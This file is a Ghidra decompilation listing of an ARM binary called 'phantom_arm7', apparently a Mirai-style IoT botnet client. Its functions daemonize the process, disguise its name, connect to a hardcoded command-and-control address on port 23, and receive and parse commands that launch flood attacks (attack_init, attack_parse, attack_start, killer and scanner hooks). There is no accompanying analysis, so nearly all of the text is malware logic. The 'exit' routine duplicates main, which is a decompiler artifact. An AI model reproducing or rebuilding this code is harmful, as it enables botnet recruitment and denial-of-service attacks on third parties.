/*
 * Decompilato con Ghidra 11.4.3
 * Programma: phantom_arm7
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- _init @ 000100d4 ----

int _init(EVP_PKEY_CTX *ctx)

{
  return (int)ctx;
}

// ---- exit @ 000100e0 ----
void exit(int __status)

{
  uint uVar1;
  uint uVar2;
  uint16_t uVar3;
  int extraout_r0;
  undefined4 uVar4;
  uint32_t uVar5;
  void *__buf;
  __pid_t _Var6;
  undefined4 *extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  undefined4 *puVar7;
  uint uVar8;
  sockaddr *__addr;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  int iVar12;
  uint uVar13;
  uint *puVar14;
  byte bStack_609;
  size_t sStack_608;
  uint auStack_604 [5];
  undefined1 auStack_5f0 [32];
  undefined1 auStack_5d0 [32];
  sigset_t sStack_5b0;
  uint auStack_530 [32];
  uint auStack_4b0 [32];
  socklen_t asStack_430 [2];
  undefined4 uStack_428;
  undefined4 uStack_424;
  undefined4 uStack_420;
  undefined4 uStack_41c;
  int iStack_2c;
  
  dummy();
  libc_exit_fini();
  __stdio_exit_needed();
  _Exit(__status);
  iVar11 = DAT_00010800 + 0x10128;
  sStack_608 = 0;
  iStack_2c = __status;
  sigemptyset(&sStack_5b0);
  sigaddset(&sStack_5b0,2);
  sigprocmask(0,&sStack_5b0,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_00010804 + 0x10164));
  uVar4 = util_local_addr();
  puVar7 = *(undefined4 **)(iVar11 + DAT_00010808);
  *puVar7 = uVar4;
  __addr = *(sockaddr **)(iVar11 + DAT_0001080c);
  __addr->sa_family = 2;
  uVar5 = htonl(0x2e112a29);
  *(uint32_t *)(__addr->sa_data + 2) = uVar5;
  uVar3 = htons(0x17);
  *(uint16_t *)__addr->sa_data = uVar3;
  table_init();
  *(int *)(DAT_00010810 + 0x101bc) = DAT_00010814 + 0x101c0;
  rand_init();
  util_zero(auStack_5d0,0x20);
  if ((extraout_r0 == 2) && (iVar11 = util_strlen(extraout_r1[1]), iVar11 < 0x20)) {
    util_strcpy(auStack_5d0,extraout_r1[1]);
    uVar10 = extraout_r1[1];
    uVar4 = util_strlen(uVar10);
    util_zero(uVar10,uVar4);
  }
  else {
    iVar9 = DAT_00010818 + 0x101f0;
    iVar11 = util_strlen(iVar9);
    if (iVar11 < 0x20) {
      util_strcpy(auStack_5d0,iVar9);
    }
  }
  uVar4 = rand_next();
  iVar11 = util_strlen(*extraout_r1);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*extraout_r1);
  rand_alpha_str(auStack_5f0,iVar11 + extraout_r1_00);
  uVar4 = *extraout_r1;
  auStack_5f0[iVar11 + extraout_r1_00] = 0;
  util_strcpy(uVar4,auStack_5f0);
  util_zero(auStack_5f0,0x20);
  uVar4 = rand_next();
  iVar11 = util_strlen(*extraout_r1);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*extraout_r1);
  rand_alpha_str(auStack_5f0,iVar11 + extraout_r1_01);
  auStack_5f0[iVar11 + extraout_r1_01] = 0;
  prctl(0xf,auStack_5f0);
  table_unlock_val(3);
  __buf = (void *)table_retrieve_val(3,&sStack_608);
  write(1,__buf,sStack_608);
  write(1,(void *)(DAT_0001081c + 0x102fc),1);
  table_lock_val(3);
  _Var6 = fork();
  if (0 < _Var6) {
    return;
  }
  setsid();
  close(0);
  close(1);
  close(2);
  iVar11 = 0;
  auStack_4b0[0] = *(uint *)(DAT_00010820 + 0x10398);
  auStack_4b0[1] = *(undefined4 *)(DAT_00010820 + 0x1039c);
  auStack_4b0[2] = *(undefined4 *)(DAT_00010820 + 0x103a0);
  puVar14 = auStack_4b0;
  do {
    iVar9 = open((char *)*puVar14,0x42,0x1b6);
    if (iVar9 != -1) {
      asStack_430[0] = 1;
      uStack_428 = 0;
      uStack_424 = 0;
      uStack_420 = 0;
      uStack_41c = 0;
      iVar11 = fcntl(iVar9,0xd,asStack_430);
      if (iVar11 == -1) {
        close(iVar9);
        _exit(0);
      }
      break;
    }
    iVar11 = iVar11 + 1;
    puVar14 = puVar14 + 1;
  } while (iVar11 != 3);
  attack_init();
  killer_init();
  watchdog_maintain();
  start_scanner();
  iVar11 = 0;
LAB_00010410:
  do {
    while( true ) {
      do {
        memset(auStack_530,0,0x80);
        memset(auStack_4b0,0,0x80);
        uVar8 = *(uint *)(DAT_00010824 + 0x1043c);
        if (uVar8 != 0xffffffff) {
          auStack_4b0[(uVar8 >> 5) - 0x20] = 1 << (uVar8 & 0x1f);
        }
        puVar14 = (uint *)(DAT_00010828 + 0x10470);
        uVar13 = *puVar14;
        if (uVar13 == 0xffffffff) {
          uVar8 = socket(2,1,0);
          *puVar14 = uVar8;
          if (uVar8 == 0xffffffff) {
            uVar8 = *(uint *)(DAT_00010854 + 0x10760);
            uVar13 = 0xffffffff;
          }
          else {
            uVar13 = fcntl(uVar8,3,0);
            fcntl(uVar8,4,uVar13 | 0x800);
            if (*(code **)(DAT_00010840 + 0x10634) != (code *)0x0) {
              (**(code **)(DAT_00010840 + 0x10634))();
            }
            puVar14 = (uint *)(DAT_00010844 + 0x10658);
            *(undefined1 *)(DAT_00010848 + 0x10660) = 1;
            connect(*puVar14,__addr,0x10);
            uVar13 = *puVar14;
            uVar8 = *(uint *)(DAT_0001084c + 0x10678);
          }
        }
        uVar2 = 1 << (uVar13 & 0x1f);
        uVar1 = uVar13 >> 5;
        if (*(char *)(DAT_0001082c + 0x10490) == '\0') {
          auStack_4b0[uVar1 - 0x20] = auStack_4b0[uVar1 - 0x20] | uVar2;
        }
        else {
          auStack_4b0[uVar1] = auStack_4b0[uVar1] | uVar2;
        }
        if ((int)uVar13 < (int)uVar8) {
          uVar13 = uVar8;
        }
        auStack_604[3] = 0;
        auStack_604[4] = 0;
        auStack_604[1] = 10;
        auStack_604[2] = 0;
        iVar9 = __select_time64(uVar13 + 1,auStack_530,auStack_4b0,0,auStack_604 + 1);
      } while (iVar9 == -1);
      iVar12 = iVar11;
      if (iVar9 == 0) {
        asStack_430[0] = asStack_430[0] & 0xffff0000;
        iVar12 = iVar11 + 1;
        if (((uint)(iVar11 * -0x55555555) >> 1 | iVar11 * -0x80000000) < 0x2aaaaaab) {
          send(*(int *)(DAT_00010830 + 0x10518),asStack_430,2,0x4000);
        }
      }
      puVar14 = (uint *)(DAT_00010838 + 0x10544);
      uVar8 = *puVar14;
      iVar11 = iVar12;
      if (*(char *)(DAT_00010834 + 0x10540) == '\0') break;
      *(char *)(DAT_00010834 + 0x10540) = '\0';
      if ((auStack_4b0[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) {
        if (uVar8 != 0xffffffff) {
          close(uVar8);
        }
        *(undefined4 *)(DAT_0001083c + 0x10598) = 0xffffffff;
        sleep(1);
      }
      else {
        auStack_604[0] = 0;
        asStack_430[0] = 4;
        getsockopt(uVar8,1,4,auStack_604,asStack_430);
        if (auStack_604[0] == 0) {
          bStack_609 = util_strlen(auStack_5d0);
          uVar4 = util_local_addr();
          iVar9 = DAT_00010850;
          *puVar7 = uVar4;
          send(*puVar14,(void *)(iVar9 + 0x10718),4,0x4000);
          send(*puVar14,&bStack_609,1,0x4000);
          if (bStack_609 != 0) {
            send(*puVar14,auStack_5d0,(uint)bStack_609,0x4000);
          }
        }
        else {
          close(*puVar14);
          *puVar14 = 0xffffffff;
          uVar8 = rand_next();
          sleep(uVar8 % 10 + 1);
        }
      }
    }
  } while ((uVar8 == 0xffffffff) || ((auStack_4b0[(uVar8 >> 5) - 0x20] >> (uVar8 & 0x1f) & 1) == 0))
  ;
  auStack_604[0] = auStack_604[0] & 0xffff0000;
  iVar9 = recv_full(uVar8,auStack_604,2);
  if (iVar9 == 2) goto LAB_00010764;
  goto LAB_000105e4;
LAB_00010764:
  uVar3 = ntohs((uint16_t)auStack_604[0]);
  auStack_604[0] = CONCAT22(auStack_604[0]._2_2_,uVar3);
  if (uVar3 != 0) {
    if (uVar3 < 0x401) {
      uVar8 = recv_full(*puVar14,asStack_430,uVar3);
      if ((auStack_604[0] & 0xffff) == uVar8) {
        if ((auStack_604[0] & 0xffff) != 0) {
          attack_parse(asStack_430);
        }
      }
      else {
LAB_000105e4:
        teardown_connection();
      }
    }
    else {
      close(*puVar14);
      *puVar14 = 0xffffffff;
    }
  }
  goto LAB_00010410;
}

// ---- main @ 000100fc ----
undefined4 main(int param_1,undefined4 *param_2)

{
  uint uVar1;
  uint uVar2;
  uint16_t uVar3;
  undefined4 uVar4;
  uint32_t uVar5;
  void *__buf;
  __pid_t _Var6;
  int extraout_r1;
  int extraout_r1_00;
  undefined4 *puVar7;
  uint uVar8;
  sockaddr *__addr;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  int iVar12;
  uint uVar13;
  uint *puVar14;
  byte local_601;
  size_t local_600;
  uint local_5fc [5];
  undefined1 auStack_5e8 [32];
  undefined1 auStack_5c8 [32];
  sigset_t sStack_5a8;
  uint auStack_528 [32];
  uint auStack_4a8 [32];
  socklen_t local_428 [2];
  undefined4 local_420;
  undefined4 uStack_41c;
  undefined4 local_418;
  undefined4 uStack_414;
  
  iVar11 = DAT_00010800 + 0x10128;
  local_600 = 0;
  sigemptyset(&sStack_5a8);
  sigaddset(&sStack_5a8,2);
  sigprocmask(0,&sStack_5a8,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_00010804 + 0x10164));
  uVar4 = util_local_addr();
  puVar7 = *(undefined4 **)(iVar11 + DAT_00010808);
  *puVar7 = uVar4;
  __addr = *(sockaddr **)(iVar11 + DAT_0001080c);
  __addr->sa_family = 2;
  uVar5 = htonl(0x2e112a29);
  *(uint32_t *)(__addr->sa_data + 2) = uVar5;
  uVar3 = htons(0x17);
  *(uint16_t *)__addr->sa_data = uVar3;
  table_init();
  *(int *)(DAT_00010810 + 0x101bc) = DAT_00010814 + 0x101c0;
  rand_init();
  util_zero(auStack_5c8,0x20);
  if ((param_1 == 2) && (iVar11 = util_strlen(param_2[1]), iVar11 < 0x20)) {
    util_strcpy(auStack_5c8,param_2[1]);
    uVar10 = param_2[1];
    uVar4 = util_strlen(uVar10);
    util_zero(uVar10,uVar4);
  }
  else {
    iVar9 = DAT_00010818 + 0x101f0;
    iVar11 = util_strlen(iVar9);
    if (iVar11 < 0x20) {
      util_strcpy(auStack_5c8,iVar9);
    }
  }
  uVar4 = rand_next();
  iVar11 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*param_2);
  rand_alpha_str(auStack_5e8,iVar11 + extraout_r1);
  uVar4 = *param_2;
  auStack_5e8[iVar11 + extraout_r1] = 0;
  util_strcpy(uVar4,auStack_5e8);
  util_zero(auStack_5e8,0x20);
  uVar4 = rand_next();
  iVar11 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar4,0x14 - iVar11);
  iVar11 = util_strlen(*param_2);
  rand_alpha_str(auStack_5e8,iVar11 + extraout_r1_00);
  auStack_5e8[iVar11 + extraout_r1_00] = 0;
  prctl(0xf,auStack_5e8);
  table_unlock_val(3);
  __buf = (void *)table_retrieve_val(3,&local_600);
  write(1,__buf,local_600);
  write(1,(void *)(DAT_0001081c + 0x102fc),1);
  table_lock_val(3);
  _Var6 = fork();
  if (0 < _Var6) {
    return 0;
  }
  setsid();
  close(0);
  close(1);
  close(2);
  iVar11 = 0;
  auStack_4a8[0] = *(uint *)(DAT_00010820 + 0x10398);
  auStack_4a8[1] = *(undefined4 *)(DAT_00010820 + 0x1039c);
  auStack_4a8[2] = *(undefined4 *)(DAT_00010820 + 0x103a0);
  puVar14 = auStack_4a8;
  do {
    iVar9 = open((char *)*puVar14,0x42,0x1b6);
    if (iVar9 != -1) {
      local_428[0] = 1;
      local_420 = 0;
      uStack_41c = 0;
      local_418 = 0;
      uStack_414 = 0;
      iVar11 = fcntl(iVar9,0xd,local_428);
      if (iVar11 == -1) {
        close(iVar9);
        _exit(0);
      }
      break;
    }
    iVar11 = iVar11 + 1;
    puVar14 = puVar14 + 1;
  } while (iVar11 != 3);
  attack_init();
  killer_init();
  watchdog_maintain();
  start_scanner();
  iVar11 = 0;
LAB_00010410:
  do {
    while( true ) {
      do {
        memset(auStack_528,0,0x80);
        memset(auStack_4a8,0,0x80);
        uVar8 = *(uint *)(DAT_00010824 + 0x1043c);
        if (uVar8 != 0xffffffff) {
          auStack_4a8[(uVar8 >> 5) - 0x20] = 1 << (uVar8 & 0x1f);
        }
        puVar14 = (uint *)(DAT_00010828 + 0x10470);
        uVar13 = *puVar14;
        if (uVar13 == 0xffffffff) {
          uVar8 = socket(2,1,0);
          *puVar14 = uVar8;
          if (uVar8 == 0xffffffff) {
            uVar8 = *(uint *)(DAT_00010854 + 0x10760);
            uVar13 = 0xffffffff;
          }
          else {
            uVar13 = fcntl(uVar8,3,0);
            fcntl(uVar8,4,uVar13 | 0x800);
            if (*(code **)(DAT_00010840 + 0x10634) != (code *)0x0) {
              (**(code **)(DAT_00010840 + 0x10634))();
            }
            puVar14 = (uint *)(DAT_00010844 + 0x10658);
            *(undefined1 *)(DAT_00010848 + 0x10660) = 1;
            connect(*puVar14,__addr,0x10);
            uVar13 = *puVar14;
            uVar8 = *(uint *)(DAT_0001084c + 0x10678);
          }
        }
        uVar2 = 1 << (uVar13 & 0x1f);
        uVar1 = uVar13 >> 5;
        if (*(char *)(DAT_0001082c + 0x10490) == '\0') {
          auStack_4a8[uVar1 - 0x20] = auStack_4a8[uVar1 - 0x20] | uVar2;
        }
        else {
          auStack_4a8[uVar1] = auStack_4a8[uVar1] | uVar2;
        }
        if ((int)uVar13 < (int)uVar8) {
          uVar13 = uVar8;
        }
        local_5fc[3] = 0;
        local_5fc[4] = 0;
        local_5fc[1] = 10;
        local_5fc[2] = 0;
        iVar9 = __select_time64(uVar13 + 1,auStack_528,auStack_4a8,0,local_5fc + 1);
      } while (iVar9 == -1);
      iVar12 = iVar11;
      if (iVar9 == 0) {
        local_428[0] = local_428[0] & 0xffff0000;
        iVar12 = iVar11 + 1;
        if (((uint)(iVar11 * -0x55555555) >> 1 | iVar11 * -0x80000000) < 0x2aaaaaab) {
          send(*(int *)(DAT_00010830 + 0x10518),local_428,2,0x4000);
        }
      }
      puVar14 = (uint *)(DAT_00010838 + 0x10544);
      uVar8 = *puVar14;
      iVar11 = iVar12;
      if (*(char *)(DAT_00010834 + 0x10540) == '\0') break;
      *(char *)(DAT_00010834 + 0x10540) = '\0';
      if ((auStack_4a8[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) {
        if (uVar8 != 0xffffffff) {
          close(uVar8);
        }
        *(undefined4 *)(DAT_0001083c + 0x10598) = 0xffffffff;
        sleep(1);
      }
      else {
        local_5fc[0] = 0;
        local_428[0] = 4;
        getsockopt(uVar8,1,4,local_5fc,local_428);
        if (local_5fc[0] == 0) {
          local_601 = util_strlen(auStack_5c8);
          uVar4 = util_local_addr();
          iVar9 = DAT_00010850;
          *puVar7 = uVar4;
          send(*puVar14,(void *)(iVar9 + 0x10718),4,0x4000);
          send(*puVar14,&local_601,1,0x4000);
          if (local_601 != 0) {
            send(*puVar14,auStack_5c8,(uint)local_601,0x4000);
          }
        }
        else {
          close(*puVar14);
          *puVar14 = 0xffffffff;
          uVar8 = rand_next();
          sleep(uVar8 % 10 + 1);
        }
      }
    }
  } while ((uVar8 == 0xffffffff) || ((auStack_4a8[(uVar8 >> 5) - 0x20] >> (uVar8 & 0x1f) & 1) == 0))
  ;
  local_5fc[0] = local_5fc[0] & 0xffff0000;
  iVar9 = recv_full(uVar8,local_5fc,2);
  if (iVar9 == 2) goto LAB_00010764;
  goto LAB_000105e4;
LAB_00010764:
  uVar3 = ntohs((uint16_t)local_5fc[0]);
  local_5fc[0] = CONCAT22(local_5fc[0]._2_2_,uVar3);
  if (uVar3 != 0) {
    if (uVar3 < 0x401) {
      uVar8 = recv_full(*puVar14,local_428,uVar3);
      if ((local_5fc[0] & 0xffff) == uVar8) {
        if ((local_5fc[0] & 0xffff) != 0) {
          attack_parse(local_428);
        }
      }
      else {
LAB_000105e4:
        teardown_connection();
      }
    }
    else {
      close(*puVar14);
      *puVar14 = 0xffffffff;
    }
  }
  goto LAB_00010410;
}

// ---- _start @ 00010858 ----
void processEntry _start(void)

{
  _start_c();
  halt_baddata();
}

// ---- _start_c @ 0001087c ----

void _start_c(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  
  iVar1 = DAT_000108c4 + 0x1089c;
  __libc_start_main(*(undefined4 *)(iVar1 + DAT_000108cc),*param_1,param_1 + 1,
                    *(undefined4 *)(iVar1 + DAT_000108c8),*(undefined4 *)(iVar1 + DAT_000108d0),0,
                    param_3);
  return;
}

// ---- deregister_tm_clones @ 000108d4 ----

void deregister_tm_clones(void)

{
  if (DAT_000108f8 == DAT_000108f4) {
    return;
  }
  if (DAT_000108fc == (code *)0x0) {
    return;
  }
  (*DAT_000108fc)();
  return;
}

// ---- register_tm_clones @ 00010900 ----

void register_tm_clones(void)

{
  if ((DAT_00010930 - DAT_0001092c >> 2) - (DAT_00010930 - DAT_0001092c >> 0x1f) >> 1 == 0) {
    return;
  }
  if (DAT_00010934 == (code *)0x0) {
    return;
  }
  (*DAT_00010934)();
  return;
}

// ---- __do_global_dtors_aux @ 00010938 ----

undefined4 __do_global_dtors_aux(undefined4 param_1)

{
  char *pcVar1;
  undefined4 uVar2;
  
  pcVar1 = DAT_00010970;
  if (*DAT_00010970 != '\0') {
    return param_1;
  }
  uVar2 = deregister_tm_clones();
  if (DAT_00010974 != 0) {
    uVar2 = DAT_00010978;
  }
  *pcVar1 = '\x01';
  return uVar2;
}

// ---- frame_dummy @ 0001097c ----

void frame_dummy(void)

{
  if (DAT_000109a4 != 0) {
    register_tm_clones(DAT_000109ac,DAT_000109a8);
    return;
  }
  register_tm_clones();
  return;
}

// ---- attack_init @ 000109b0 ----

undefined4 attack_init(void)

{
  byte bVar1;
  int iVar2;
  undefined4 *puVar3;
  int iVar4;
  byte *pbVar5;
  int *piVar6;
  int iVar7;
  
  iVar7 = DAT_00010d90;
  pbVar5 = (byte *)(DAT_00010d8c + 0x109cc);
  puVar3 = (undefined4 *)calloc(1,8);
  iVar7 = iVar7 + 0x109d8;
  bVar1 = *pbVar5;
  piVar6 = (int *)(DAT_00010d94 + 0x109e8);
  *puVar3 = *(undefined4 *)(iVar7 + DAT_00010d98);
  iVar4 = realloc(*piVar6,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010d9c;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 1;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010da0;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 2;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010da4;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 3;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010da8;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 9;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010dac;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 4;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010db0;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 5;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010db4;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 6;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010db8;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 0xb;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010dbc;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 7;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010dc0;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 8;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar4 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar4;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar4 + (uint)bVar1 * 4) = puVar3;
  puVar3 = (undefined4 *)calloc(1,8);
  iVar2 = DAT_00010dc4;
  bVar1 = *pbVar5;
  *(undefined1 *)(puVar3 + 1) = 10;
  *puVar3 = *(undefined4 *)(iVar7 + iVar2);
  iVar7 = realloc(iVar4,(bVar1 + 1) * 4);
  bVar1 = *pbVar5;
  *piVar6 = iVar7;
  *pbVar5 = bVar1 + 1;
  *(undefined4 **)(iVar7 + (uint)bVar1 * 4) = puVar3;
  return 1;
}

// ---- attack_start @ 00010dc8 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  int *piVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
      exit(0);
    }
    if (*(byte *)(DAT_00010e9c + 0x10e28) != 0) {
      piVar3 = (int *)(*(int *)(DAT_00010ea0 + 0x10e40) + -4);
      uVar2 = 0;
      do {
        piVar3 = piVar3 + 1;
        if (*(byte *)((undefined4 *)*piVar3 + 1) == param_2) {
          (**(code **)*piVar3)(param_3,param_4,param_5,param_6);
          break;
        }
        uVar2 = uVar2 + 1;
      } while (*(byte *)(DAT_00010e9c + 0x10e28) != uVar2);
    }
  }
  exit(0);
}

// ---- attack_parse @ 00010ea4 ----

void attack_parse(uint32_t *param_1,uint param_2)

{
  byte bVar1;
  uint32_t uVar2;
  uint32_t uVar3;
  undefined2 *puVar4;
  void *pvVar5;
  int iVar6;
  void *pvVar7;
  int *piVar8;
  undefined4 uVar9;
  undefined4 *puVar10;
  undefined2 *puVar11;
  undefined2 *puVar12;
  int iVar13;
  undefined4 *puVar14;
  uint __nmemb;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  
  if (param_2 < 4) {
    return;
  }
  uVar3 = ntohl(*param_1);
  if (param_2 == 4) {
    return;
  }
  uVar2 = param_1[1];
  if (param_2 == 5) {
    return;
  }
  bVar1 = *(byte *)((int)param_1 + 5);
  uVar17 = (uint)bVar1;
  if (uVar17 == 0) {
    return;
  }
  uVar16 = uVar17 * 5;
  if (param_2 - 6 < uVar16) {
    return;
  }
  puVar4 = (undefined2 *)calloc(uVar17,0x18);
  puVar14 = (undefined4 *)((int)param_1 + 6);
  puVar10 = puVar14;
  puVar11 = puVar4;
  do {
    uVar9 = *puVar10;
    puVar12 = puVar11 + 0xc;
    *(undefined4 *)(puVar11 + 8) = uVar9;
    *(undefined4 *)(puVar11 + 2) = uVar9;
    *puVar11 = 2;
    *(undefined1 *)(puVar11 + 10) = *(undefined1 *)(puVar10 + 1);
    puVar10 = (undefined4 *)((int)puVar10 + 5);
    puVar11 = puVar12;
  } while (puVar12 != puVar4 + (short)(ushort)bVar1 * 0xc);
  iVar13 = (param_2 - 6) + uVar17 * -5;
  if (iVar13 == 0) {
    if (puVar4 == (undefined2 *)0x0) {
      return;
    }
    free(puVar4);
    return;
  }
  __nmemb = (uint)*(byte *)((int)puVar14 + uVar16);
  if (__nmemb == 0) {
    pvVar5 = (void *)0x0;
LAB_00011078:
    piVar8 = __errno_location();
    *piVar8 = 0;
    attack_start(uVar3,(char)uVar2,uVar17,puVar4,__nmemb,pvVar5);
LAB_000110a0:
    if (puVar4 != (undefined2 *)0x0) goto LAB_0001100c;
  }
  else {
    iVar13 = iVar13 + -1;
    pvVar5 = calloc(__nmemb,8);
    if (iVar13 == 0) goto LAB_000110a0;
    *(undefined1 *)((int)pvVar5 + 4) = *(undefined1 *)((int)puVar14 + uVar16 + 1);
    if (iVar13 != 1) {
      iVar6 = (int)puVar14 + uVar16 + 1;
      uVar16 = 0;
      while( true ) {
        uVar15 = (uint)*(byte *)(iVar6 + 1);
        iVar18 = iVar6 + 2;
        if (iVar13 + -2 < (int)uVar15) break;
        pvVar7 = calloc(uVar15 + 1,1);
        *(void **)((int)pvVar5 + uVar16 * 8) = pvVar7;
        util_memcpy(pvVar7,iVar18,uVar15);
        uVar16 = uVar16 + 1;
        iVar13 = (iVar13 + -2) - uVar15;
        iVar6 = iVar18 + uVar15;
        if (uVar16 == __nmemb) goto LAB_00011078;
        if ((iVar13 == 0) ||
           (*(undefined1 *)((int)pvVar5 + uVar16 * 8 + 4) = *(undefined1 *)(iVar18 + uVar15),
           iVar13 == 1)) break;
      }
    }
    if (puVar4 == (undefined2 *)0x0) goto LAB_0001101c;
LAB_0001100c:
    free(puVar4);
  }
  if (pvVar5 == (void *)0x0) {
    return;
  }
LAB_0001101c:
  if (__nmemb != 0) {
    uVar17 = 0;
    do {
      iVar13 = uVar17 * 8;
      uVar17 = uVar17 + 1;
      if (*(int *)((int)pvVar5 + iVar13) != 0) {
        free();
      }
    } while (__nmemb != uVar17);
  }
  free(pvVar5);
  return;
}

// ---- attack_get_opt_str @ 000110b4 ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_1 == 0) {
    return param_4;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
    if (*(byte *)(param_2 + 1) == param_3) {
      return *param_2;
    }
    param_2 = param_2 + 2;
  } while (iVar1 != param_1);
  return param_4;
}

// ---- attack_get_opt_int @ 000110f4 ----

undefined4 attack_get_opt_int(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return param_4;
        }
        uVar1 = util_atoi(*param_2,10);
        return uVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// ---- attack_get_opt_ip @ 00011144 ----

in_addr_t attack_get_opt_ip(int param_1,undefined4 *param_2,uint param_3,in_addr_t param_4)

{
  in_addr_t iVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if ((char *)*param_2 == (char *)0x0) {
          return param_4;
        }
        iVar1 = inet_addr((char *)*param_2);
        return iVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

